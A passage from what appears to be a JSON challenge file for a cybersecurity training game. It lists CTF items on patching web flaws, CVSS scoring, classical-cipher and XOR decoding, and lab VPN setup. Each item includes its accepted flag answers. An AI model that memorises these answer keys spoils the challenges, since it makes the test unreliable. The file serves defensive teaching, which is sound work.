      "actionExample": "patch regex re2-limit",
      "hint": "Step 1: grep 920230 /var/log/waf.log  |  Step 2: patch regex re2-limit",
      "toolHint": "patch",
      "lesson": "Avoid nested quantifiers like (a+)+, cap input length, and use linear-time RE2 regex engines."
    },
    {
      "num": 172,
      "id": "CTF-172",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Bounty #32: Live Insecure Deserialization Removal",
      "prompt": "[⚡ LIVE ACTION] Replace unsafe Python pickle.loads() session cookies with signed data-only JSON LIVE via \"patch session use-json\"!",
      "answers": [
        "fs{patch_session_json}"
      ],
      "actionPatterns": [
        "^patch\\s+session\\s+use-json$"
      ],
      "actionExample": "patch session use-json",
      "hint": "Execute live command: patch session use-json",
      "toolHint": "patch",
      "lesson": "Never deserialize untrusted pickle/yaml.load/ObjectInputStream payloads — use strict signed JSON."
    },
    {
      "num": 173,
      "id": "CTF-173",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Bounty #33: Live GraphQL Batching & Complexity Cap",
      "prompt": "[⚡ LIVE ACTION] Inspect \"grep graphql /var/log/nginx/access.log\" — 500 aliased login mutations bypassed HTTP rate limits! Enforce query complexity/alias caps LIVE via \"patch graphql complexity-limit\"!",
      "answers": [
        "fs{gql_batch_500}",
        "fs{patch_gql_cost}"
      ],
      "actionPatterns": [
        "^patch\\s+graphql\\s+complexity-limit$"
      ],
      "actionExample": "patch graphql complexity-limit",
      "hint": "Step 1: grep graphql /var/log/nginx/access.log  |  Step 2: patch graphql complexity-limit",
      "toolHint": "patch",
      "lesson": "Enforce GraphQL alias caps, depth/cost limits, and per-resolver rate limiting."
    },
    {
      "num": 174,
      "id": "CTF-174",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Bounty #34: Live Web Cache Deception Hunt & Fix",
      "prompt": "[⚡ LIVE ACTION] Probe \"curl -i http://10.10.35.60/account/settings/avatar.css\" — private HTML was cached publicly by CDN! Enforce Cache-Control: private, no-store LIVE via \"patch cache no-store\"!",
      "answers": [
        "fs{cache_decept_3560}",
        "fs{cache_decept_css}",
        "fs{patch_cache_nostore}"
      ],
      "actionPatterns": [
        "^patch\\s+cache\\s+no-store$"
      ],
      "actionExample": "patch cache no-store",
      "hint": "Step 1: curl -i http://10.10.35.60/account/settings/avatar.css  |  Step 2: patch cache no-store",
      "toolHint": "patch",
      "lesson": "Send Cache-Control: private, no-store on authenticated routes and never cache by URL extension alone."
    },
    {
      "num": 175,
      "id": "CTF-175",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Bounty #35: Live JWT jku/kid Header Injection Lock",
      "prompt": "[⚡ LIVE ACTION] In \"/opt/app/jwt_verify.js\", untrusted jku URLs let attackers supply their own signing key! Pin local JWKS LIVE via \"patch jwt ignore-jku\"!",
      "answers": [
        "fs{patch_jwt_nojku}"
      ],
      "actionPatterns": [
        "^patch\\s+jwt\\s+ignore-jku$"
      ],
      "actionExample": "patch jwt ignore-jku",
      "hint": "Execute live command: patch jwt ignore-jku",
      "toolHint": "patch",
      "lesson": "Never fetch JWT verification keys from client-controlled header URLs (jku/x5u)."
    },
    {
      "num": 176,
      "id": "CTF-176",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Bounty #36: Live Hash Identification & Weak Secret Audit",
      "prompt": "[CRYPTO LAB] Audit weak password hash \"0192023a7bbd73250516f069df18b500\" inside TerminalDeck's offline \"codec\" (select Hash Verify) — submit the weak plaintext password it matches!",
      "answers": [
        "admin123"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Open \"codec\" -> paste hash -> click \"Hash Verify\" (or run hashid + test common weak passwords)!",
      "toolHint": "codec",
      "lesson": "Unsalted MD5 weak passwords crack in milliseconds — enforce Argon2id and 16+ char random secrets."
    },
    {
      "num": 177,
      "id": "CTF-177",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "Vigenere Cipher Decryption Lab",
      "prompt": "[CRYPTO LAB] Decrypt this Vigenere insider note (key \"CYBER\"): \"YFJXVJYUHVHCOWV\" using \"vigenere-dec CYBER <text>\"!",
      "answers": [
        "whitehatdefense",
        "fs{whitehatdefense}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: vigenere-dec CYBER <ciphertext>",
      "toolHint": "vigenere-dec",
      "lesson": "Polyalphabetic Vigenere ciphers fall rapidly once key length and letter frequency are analyzed."
    },
    {
      "num": 178,
      "id": "CTF-178",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "Repeating-Key XOR Stream Recovery",
      "prompt": "[CRYPTO LAB] Malware config XORed with repeating ASCII key \"KEY\": \"0d 16 22 06 10 15 1f 0c 06 13 0a 0b 14 0a 12 36\". Decrypt using \"xor KEY <hex>\"!",
      "answers": [
        "fs{multi_xor_ok}",
        "multi_xor_ok"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: xor KEY <hex bytes>",
      "toolHint": "xor",
      "lesson": "Repeating-key XOR is common in commodity malware configs; decode offline without leaking payloads."
    },
    {
      "num": 179,
      "id": "CTF-179",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Solid Logic",
      "title": "ASCII Decimal Array Reconstruction",
      "prompt": "[CRYPTO LAB] Obfuscated JS String.fromCharCode() array from WAF alert: \"70 83 123 68 69 67 95 79 75 125\". Run \"dec2txt\" to inspect it!",
      "answers": [
        "fs{dec_ok}",
        "dec_ok"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: dec2txt 70 83 123 68 69 67 95 79 75 125",
      "toolHint": "dec2txt",
      "lesson": "Attackers hide strings in decimal char-code arrays to bypass literal string filters."
    },
    {
      "num": 180,
      "id": "CTF-180",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Tactical",
      "title": "URL + Base64 Double-Decode OAuth Triage",
      "prompt": "[CRYPTO LAB] Suspicious OAuth state intercepted: \"%52%6C%4E%37%54%30%46%56%56%45%68%66%51%30%78%46%51%55%35%39\". Chain \"urldec\" -> \"b64dec\" (or \"autodecode\")!",
      "answers": [
        "fs{oauth_clean}",
        "oauth_clean"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: autodecode <str>",
      "toolHint": "autodecode",
      "lesson": "Unwrapping OAuth state layers reveals hidden redirect/CSRF tampering."
    },
    {
      "num": 181,
      "id": "CTF-181",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Bounty #37: Live GitHub Actions Pwn-Request Patch",
      "prompt": "[⚡ LIVE ACTION] Inspect \"/opt/app/github-ci.yml\" (\"cat /opt/app/github-ci.yml\") — pull_request_target executes untrusted fork PR code with secrets! Switch to safe read-only PR trigger LIVE via \"patch ci pull_request\"!",
      "answers": [
        "fs{ci_pr_safe_2027}",
        "fs{patch_ci_pr}"
      ],
      "actionPatterns": [
        "^patch\\s+ci\\s+pull_request$"
      ],
      "actionExample": "patch ci pull_request",
      "hint": "Step 1: cat /opt/app/github-ci.yml  |  Step 2: patch ci pull_request",
      "toolHint": "patch",
      "lesson": "Never checkout & run untrusted fork code inside a privileged pull_request_target workflow."
    },
    {
      "num": 182,
      "id": "CTF-182",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "Bounty #38: Live Solidity Reentrancy CEI Patch",
      "prompt": "[⚡ LIVE ACTION] Audit \"/opt/app/Vault.sol\" (\"cat /opt/app/Vault.sol\") — withdraw() transfers ETH BEFORE zeroing balances! Apply Checks-Effects-Interactions + ReentrancyGuard LIVE via \"patch solidity cei-guard\"!",
      "answers": [
        "fs{cei_reentrancy_guard}",
        "fs{patch_sol_cei}"
      ],
      "actionPatterns": [
        "^patch\\s+solidity\\s+cei-guard$"
      ],
      "actionExample": "patch solidity cei-guard",
      "hint": "Step 1: cat /opt/app/Vault.sol  |  Step 2: patch solidity cei-guard",
      "toolHint": "patch",
      "lesson": "Updating state BEFORE external calls (Checks-Effects-Interactions) prevents smart-contract reentrancy drains."
    },
    {
      "num": 183,
      "id": "CTF-183",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Mobile & Hardware",
      "domain": "Bounty Triage Ops",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "Bounty #39: Live Android Exported Activity Lock",
      "prompt": "[⚡ LIVE ACTION] Inspect \"apk-inspect fintech_lab.apk\" — InternalVaultWebView sets android:exported=\"true\"! Lock internal Android components LIVE via \"patch android exported=false\"!",
      "answers": [
        "fs{apk_exported_false}",
        "fs{patch_android_exp}"
      ],
      "actionPatterns": [
        "^patch\\s+android\\s+exported=false$"
      ],
      "actionExample": "patch android exported=false",
      "hint": "Step 1: apk-inspect fintech_lab.apk  |  Step 2: patch android exported=false",
      "toolHint": "apk-inspect",
      "lesson": "Set android:exported=\"false\" on internal activities/services/providers unless explicitly required."
    },
    {
      "num": 184,
      "id": "CTF-184",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "Bounty #40: Live CVSS v3.1 SSRF Cloud Impact Triage",
      "prompt": "[BOUNTY LOGIC] Score a Scope-Changed Cloud SSRF leaking IAM admin tokens using \"cvss AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N\" and submit the exact numeric Base Score!",
      "answers": [
        "10.0",
        "10",
        "10.0 critical"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cvss AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N",
      "toolHint": "cvss",
      "lesson": "Scope-Changed unauthenticated cloud credential leaks hit maximum 10.0 Critical severity."
    },
    {
      "num": 185,
      "id": "CTF-185",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "Bounty #41: Live Database DSN Security Auditor",
      "prompt": "[CRYPTO/DB LAB] Run built-in \"dbparse Host=10.10.45.80;Port=5432;Database=prod_vault;SSLMode=disable\" to inspect the insecure database DSN and submit the database name reported!",
      "answers": [
        "prod_vault",
        "10.10.45.80:5432"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: dbparse Host=10.10.45.80;Port=5432;Database=prod_vault;SSLMode=disable",
      "toolHint": "dbparse",
      "lesson": "Always audit database DSNs for hardcoded credentials and enforce SSLMode=verify-full."
    },
    {
      "num": 186,
      "id": "CTF-186",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "Unknown Single-Byte XOR Auto-Scored Brute Force",
      "prompt": "[CRYPTO LAB] An obfuscated C2 config uses an UNKNOWN single-byte XOR key: \"2d 38 10 33 24 39 34 29 39 3e 3f 2e 34 59 5e 5d 34 24 20 16\". Run built-in \"xor-brute <hex>\" to crack it automatically!",
      "answers": [
        "fs{xor_brute_256_ok}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: xor-brute <hex bytes> — top-scored English result reveals the key & flag!",
      "toolHint": "xor-brute",
      "lesson": "Automated 256-key frequency scoring breaks single-byte XOR payloads in milliseconds offline."
    },
    {
      "num": 187,
      "id": "CTF-187",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "RC4 Stream Cipher Decryption Lab",
      "prompt": "[CRYPTO LAB] Legacy IoT protocol encrypted a diagnostic flag via RC4 (key \"SENTINEL\"): hex \"52 e7 80 c7 5d 6d ab 51 e4 0f 8c 04 6d ff 29 a1 38 37\". Decrypt offline via \"rc4 SENTINEL <hex>\"!",
      "answers": [
        "fs{rc4_legacy_bad}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: rc4 SENTINEL <hex bytes>",
      "toolHint": "rc4",
      "lesson": "RC4 has critical keystream biases and is prohibited in modern TLS/Wi-Fi — migrate to AES-GCM or ChaCha20-Poly1305."
    },
    {
      "num": 188,
      "id": "CTF-188",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "ROT18 Alphanumeric Cipher Recovery",
      "prompt": "[CRYPTO LAB] Incident ticket ID was scrambled with ROT18 (ROT13 letters + ROT5 digits): \"SF{EBG63_QRS_459}\". Decode via \"rot18\"!",
      "answers": [
        "fs{rot18_def_904}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: rot18 <ciphertext>",
      "toolHint": "rot18",
      "lesson": "ROT18 extends ROT13 to rotate decimal digits 0-9 by 5 positions as well."
    },
    {
      "num": 189,
      "id": "CTF-189",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "Caesar Brute-Force Unknown Offset",
      "prompt": "[CRYPTO LAB] C2 banner was Caesar-shifted by an unknown offset: \"WXYXGWMAXZKBW\". Run \"caesar-brute <ciphertext>\" to spot the readable phrase!",
      "answers": [
        "defendthegrid",
        "fs{defendthegrid}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: caesar-brute <ciphertext>",
      "toolHint": "caesar-brute",
      "lesson": "Automated Caesar brute-forcing reveals rotated indicators instantly offline."
    },
    {
      "num": 190,
      "id": "CTF-190",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "HMAC-SHA256 Webhook Integrity Verification",
      "prompt": "[CRYPTO LAB] Run built-in \"hmac fs-key webhook-ok\" and submit the first 8 lowercase hex characters of the computed HMAC-SHA256 signature!",
      "answers": [
        "f458480d",
        "f458480dbbf259b532638370a1281e4a9787e2363b345930cd9a4fb017298e13"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: hmac fs-key webhook-ok -> submit first 8 hex characters!",
      "toolHint": "hmac",
      "lesson": "Keyed HMAC-SHA256 guarantees both integrity and authenticity against forging."
    },
    {
      "num": 191,
      "id": "CTF-191",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Base85 / ASCII85 Obfuscated Config Unwrap",
      "prompt": "[CRYPTO LAB] Firmware loader packed an ASCII85 string: \"7T4Y\";aX,J3&P&:5sfu\". Decode offline with \"b85dec\"!",
      "answers": [
        "fs{ascii85_lab}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: b85dec <string>",
      "toolHint": "b85dec",
      "lesson": "ASCII85/Base85 packs 4 bytes into 5 printable characters and appears in PDFs, PostScript, and Git patches."
    },
    {
      "num": 192,
      "id": "CTF-192",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "Base58 Wallet / Token Format Decode",
      "prompt": "[CRYPTO LAB] Forensic dump revealed a Base58-encoded tag: \"6rjzQDBU2mSX6Xqrck\". Decode offline via \"b58dec\"!",
      "answers": [
        "fs{base58_ok}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: b58dec <string>",
      "toolHint": "b58dec",
      "lesson": "Base58 drops visually ambiguous characters (0, O, I, l) and is standard across crypto addresses and keys."
    },
    {
      "num": 193,
      "id": "CTF-193",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Cisco Type-7 Router Password Audit",
      "prompt": "[CRYPTO LAB] Legacy router backup exposed a weak Cisco Type-7 secret: \"02050D480809\". Decrypt it offline via \"cisco7 02050D480809\" to prove why Type-7 must be replaced with Type-9 scrypt!",
      "answers": [
        "cisco"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cisco7 02050D480809",
      "toolHint": "cisco7",
      "lesson": "Cisco Type-7 uses a fixed 53-byte Vigenere-XOR key table — replace it with enable algorithm-type scrypt."
    },
    {
      "num": 194,
      "id": "CTF-194",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "A1Z26 Numeric Substitution Decode",
      "prompt": "[CRYPTO LAB] Steganographic ticket note hides an A1Z26 numeric code: \"23 8 9 20 5 8 1 20 4 5 22\". Decode offline via \"a1z26-dec\"!",
      "answers": [
        "whitehatdev"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: a1z26-dec 23 8 9 20 5 8 1 20 4 5 22",
      "toolHint": "a1z26-dec",
      "lesson": "A1Z26 maps A=1..Z=26 and frequently appears as a layer inside multi-stage CTF puzzles."
    },
    {
      "num": 195,
      "id": "CTF-195",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Polybius 5x5 Grid Cipher Decode",
      "prompt": "[CRYPTO LAB] Legacy field dispatch uses Polybius coordinates: \"13 54 12 15 42 14 15 13 25\". Decode offline via \"polybius-dec\"!",
      "answers": [
        "cyberdeck"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: polybius-dec 13 54 12 15 42 14 15 13 25",
      "toolHint": "polybius-dec",
      "lesson": "Polybius squares encode letters into 2-digit row/column pairs (11..55)."
    },
    {
      "num": 196,
      "id": "CTF-196",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "Bounty Triage Ops",
      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "Bounty #50: CVSS v3.1 Scope-Changed Stored XSS",
      "prompt": "[BOUNTY LOGIC] Score a Stored XSS affecting victim browsers via \"cvss AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N\" and submit the exact numeric Base Score!",
      "answers": [
        "5.4",
        "5.4 medium"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cvss AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N",
      "toolHint": "cvss",
      "lesson": "Scope Changed (S:C) distinguishes browser-executing XSS bugs from server-only issues accurately."
    },
    {
      "num": 197,
      "id": "CTF-197",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Quad-Layer Boss (Base32 -> Rev -> ROT47)",
      "prompt": "[CRYPTO BOSS] Intercepted vault shard layered 3 times: \"JYSCI7TRGBZHI436OIYHG4BGEJGCI5I=\". Chain b32dec -> rev -> rot47!",
      "answers": [
        "fs{quad_codec_boss}",
        "quad_codec_boss"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: b32dec <tok> -> rev <out> -> rot47 <out>",
      "toolHint": "b32dec",
      "lesson": "Chaining Base32, reversal, and ROT47 offline builds real malware deobfuscation speed."
    },
    {
      "num": 198,
      "id": "CTF-198",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "JWT + Vigenere Multi-Stage Bounty Artifact",
      "prompt": "[CRYPTO BOSS] JWT: \"eyJhbGciOiJFZERTQSIsIm9wIjoiQk9VTlRZLTE5OCJ9.eyJzaWciOiJSTFpTRVVNWkJGWlhGQUcifQ.ok\". Run \"jwtdec\" then \"vigenere-dec SHIELD <sig>\"!",
      "answers": [
        "zerotrustbounty",
        "fs{zerotrustbounty}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: jwtdec <jwt> -> vigenere-dec SHIELD <sig>",
      "toolHint": "jwtdec",
      "lesson": "Combining structured token parsing with classical cipher analysis mirrors real C2 triage."
    },
    {
      "num": 199,
      "id": "CTF-199",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Codec & Crypto Lab",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Repeating-Key XOR + Base64 Payload Boss",
      "prompt": "[CRYPTO BOSS] Captured hex stream XORed with key \"APEX\" over Base64: \"13 3c 0b 6f 10 61 0f 02 14 16 17 08 19 60 13 17 13 60 29 17 13 05 13 0b 27 01 78 65\". Chain \"xor APEX <hex>\" -> \"b64dec <out>\"!",
      "answers": [
        "fs{crypto_engineer}",
        "crypto_engineer"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: xor APEX <hex> -> b64dec <output>",
      "toolHint": "xor",
      "lesson": "Deobfuscating multi-stage XOR + Base64 loaders offline protects sensitive client IOCs."
    },
    {
      "num": 200,
      "id": "CTF-200",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Crypto Finale",
      "missionType": "lab-ctf",
      "difficultyFeel": "Brutal",
      "title": "Cipher Capstone (Base64 -> Rev -> Atbash)",
      "prompt": "[CRYPTO BOSS] Unwrap the World Key Shard \"fVdPSUxEXzAwMl9JVkdIWk5XTVpJVHtIVQ==\" (b64dec -> rev -> atbash) offline!",
      "answers": [
        "fs{grandmaster_200_world}",
        "grandmaster_200_world"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: b64dec <token> -> rev <out> -> atbash <out>",
      "toolHint": "b64dec",
      "lesson": "Offline cryptographic workflows ensure zero operational leakage during high-stakes investigations."
    },
    {
      "num": 201,
      "id": "CTF-201",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "VPN Setup & Lab Ops",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Lab VPN #01 — Generate WireGuard Split-Tunnel Config",
      "prompt": "[⚡ LIVE ACTION] Generate your Cyber-Range WireGuard split-tunnel profile LIVE right now by running \"vpn-gen wireguard\" (auto-verifies without typing \"flag\"!).",
      "answers": [
        "fs{vpn_gen_wg}"
      ],
      "actionPatterns": [
        "^vpn-gen(\\s+wireguard)?$"
      ],
      "actionExample": "vpn-gen wireguard",
      "hint": "Execute live command: vpn-gen wireguard",
      "toolHint": "vpn-gen",
      "lesson": "Reviewing [Interface] Address/DNS and [Peer] AllowedIPs before bringing up a tunnel prevents routing mistakes."
    },
    {
      "num": 202,
      "id": "CTF-202",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "VPN Setup & Lab Ops",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Lab VPN #02 — Generate OpenVPN AES-256-GCM Profile",
      "prompt": "[⚡ LIVE ACTION] Generate an authenticated OpenVPN (.ovpn) cyber-range profile LIVE right now by running \"vpn-gen openvpn\"!",
      "answers": [
        "fs{vpn_gen_ovpn}"
      ],
      "actionPatterns": [
        "^vpn-gen\\s+openvpn$"
      ],
      "actionExample": "vpn-gen openvpn",
      "hint": "Execute live command: vpn-gen openvpn",
      "toolHint": "vpn-gen",
      "lesson": "OpenVPN 2.6+ with AES-256-GCM provides confidentiality and cryptographic integrity in one pass."
    },
    {
      "num": 203,
      "id": "CTF-203",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "VPN Setup & Lab Ops",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Lab VPN #03 — Bring Cyber-Range WireGuard Tunnel UP",
      "prompt": "[⚡ LIVE ACTION] Connect your workstation to the isolated 10.10.0.0/16 Cyber-Range subnet LIVE by executing \"vpn-connect wg0\" (or \"wg-quick up wg0\")!",
      "answers": [
        "fs{vpn_connected_wg0}"
      ],
      "actionPatterns": [
        "^(vpn-connect(\\s+wg0)?|wg-quick\\s+up\\s+wg0)$"
      ],
      "actionExample": "vpn-connect wg0",
      "hint": "Execute live command: vpn-connect wg0",
      "toolHint": "vpn-connect",
      "lesson": "Bringing up wg0 assigns your isolated 10.10.24.14/24 lab IP so all 12 Virtual Lab VMs become reachable."
    },
    {
      "num": 204,
      "id": "CTF-204",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "VPN Setup & Lab Ops",
      "missionType": "live-action",
      "difficultyFeel": "Warmup",
      "title": "Lab VPN #04 — Verify Active Tunnel Status",
      "prompt": "[⚡ LIVE ACTION] Confirm your tunnel interface, lab IP, and zero-leak DNS resolver LIVE by running \"vpn-status\" after connecting!",
      "answers": [
        "fs{vpn_status_verified}"
      ],
      "actionPatterns": [
        "^vpn-status$"
      ],
      "actionExample": "vpn-status",
      "hint": "Ensure VPN is connected (\"vpn-connect wg0\"), then execute: vpn-status",
      "toolHint": "vpn-status",
      "lesson": "Always verify your active wg0/tun0 IP and DNS routing before scanning authorized lab targets."
    },
    {
      "num": 205,
      "id": "CTF-205",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "category": "Misc",
      "domain": "VPN Setup & Lab Ops",
      "missionType": "live-action",
      "difficultyFeel": "Field Ready",
      "title": "Lab VPN #05 — Enumerate All 12 Virtual Lab VMs",
      "prompt": "[⚡ LIVE ACTION] With your Lab VPN connected, list all 12 isolated Cyber-Range machines LIVE by running \"boxes\"!",
      "answers": [
        "fs{boxes_enumerated_12}"
      ],
      "actionPatterns": [
        "^boxes$"
      ],
      "actionExample": "boxes",
      "hint": "Execute live command: boxes",
      "toolHint": "boxes",
      "lesson": "Mapping authorized target scope strictly before scanning is fundamental ethical security discipline."
    },
    {
      "num": 206,
      "id": "CTF-206",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "VPN Setup & Lab Ops",
      "missionType": "live-action",
      "difficultyFeel": "Tactical",
      "title": "Virtual Lab #06 — Live Tunnel DNS Leak Lock",
      "prompt": "[⚡ LIVE ACTION] Lock your WireGuard interface DNS strictly to private lab resolver 10.10.24.1 LIVE via \"patch vpn dns=10.10.24.1\"!",
      "answers": [
        "fs{patch_vpn_dns}"
      ],
      "actionPatterns": [
        "^patch\\s+vpn\\s+dns=10\\.10\\.24\\.1$"
      ],
      "actionExample": "patch vpn dns=10.10.24.1",
      "hint": "Execute live command: patch vpn dns=10.10.24.1",
      "toolHint": "patch",
      "lesson": "Binding DNS inside [Interface] prevents internal lab hostnames from leaking to ISP resolvers."
    },
    {
      "num": 207,
      "id": "CTF-207",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "category": "Misc",
      "domain": "VPN Setup & Lab Ops",
      "missionType": "live-action",
      "difficultyFeel": "Solid Logic",
      "title": "Virtual Lab #07 — Live UFW/nftables VPN Kill-Switch",
      "prompt": "[⚡ LIVE ACTION] Enforce a default-deny egress firewall kill-switch outside wg0 LIVE via \"patch vpn killswitch\" (or \"ufw default deny outgoing\")!",
      "answers": [
        "fs{patch_vpn_killswitch}"
